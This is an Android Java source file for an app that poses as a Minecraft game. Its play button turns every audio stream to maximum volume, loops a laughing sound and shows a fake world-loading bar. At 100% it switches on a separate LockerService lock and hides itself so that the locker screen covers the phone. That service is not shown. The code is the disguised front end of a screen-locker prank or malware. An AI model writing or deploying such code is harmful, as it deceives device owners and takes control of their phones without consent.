package com.example.locker;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    public static MediaPlayer mediaPlayer;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF3C8527);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("MINECRAFT");
        title.setTextSize(40);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);

        Button btnPlay = new Button(this);
        btnPlay.setText("ИГРАТЬ");
        btnPlay.setTextSize(20);
        
        layout.addView(title);
        layout.addView(btnPlay);
        setContentView(layout);

        btnPlay.setOnClickListener(v -> {
            // 1. Выкручиваем звук
            setVolumeMax();
            // 2. Запускаем музыку
            playLaughSound();

            // 3. Показываем фейковую загрузку
            layout.removeAllViews();
            TextView loadingText = new TextView(this);
            loadingText.setText("Загрузка мира... 0%");
            loadingText.setTextSize(24);
            loadingText.setTextColor(0xFFFFFFFF);
            loadingText.setGravity(Gravity.CENTER);

            ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
            progressBar.setMax(100);
            progressBar.setProgress(0);

            layout.addView(loadingText);
            layout.addView(progressBar);

            Handler handler = new Handler();
            final int[] progress = {0};

            Runnable runnable = new Runnable() {
                @Override
                public void run() {
                    if (progress[0] < 100) {
                        progress[0] += 5;
                        progressBar.setProgress(progress[0]);
                        loadingText.setText("Загрузка мира... " + progress[0] + "%");
                        handler.postDelayed(this, 50); // Ускорил загрузку (2.5 сек)
                    } else {
                        loadingText.setText("Запуск...");
                        // 4. Включаем блокировку сразу, как только загрузка дошла до 100%
                        LockerService.isLocked = true;
                        handler.postDelayed(() -> {
                            // Сворачиваем приложение, чтобы локер вылез поверх
                            moveTaskToBack(true);
                        }, 500); 
                    }
                }
            };
            handler.post(runnable);
        });
    }

    private void setVolumeMax() {
        AudioManager audioManager = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
        if (audioManager != null) {
            // Устанавливаем максимальную громкость для всех потоков
            audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
            audioManager.setStreamVolume(AudioManager.STREAM_ALARM, audioManager.getStreamMaxVolume(AudioManager.STREAM_ALARM), 0);
            audioManager.setStreamVolume(AudioManager.STREAM_SYSTEM, audioManager.getStreamMaxVolume(AudioManager.STREAM_SYSTEM), 0);
        }
    }

    private void playLaughSound() {
        try {
            int resId = getResources().getIdentifier("laugh", "raw", getPackageName());
            if (resId != 0) {
                mediaPlayer = MediaPlayer.create(this, resId);
                mediaPlayer.setLooping(true);
                mediaPlayer.start();
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public static void stopLaughSound() {
        if (mediaPlayer != null) {
            try {
                if (mediaPlayer.isPlaying()) {
                    mediaPlayer.stop();
                }
                mediaPlayer.release();
            } catch (Exception e) {
                e.printStackTrace();
            }
            mediaPlayer = null;
        }
    }
}
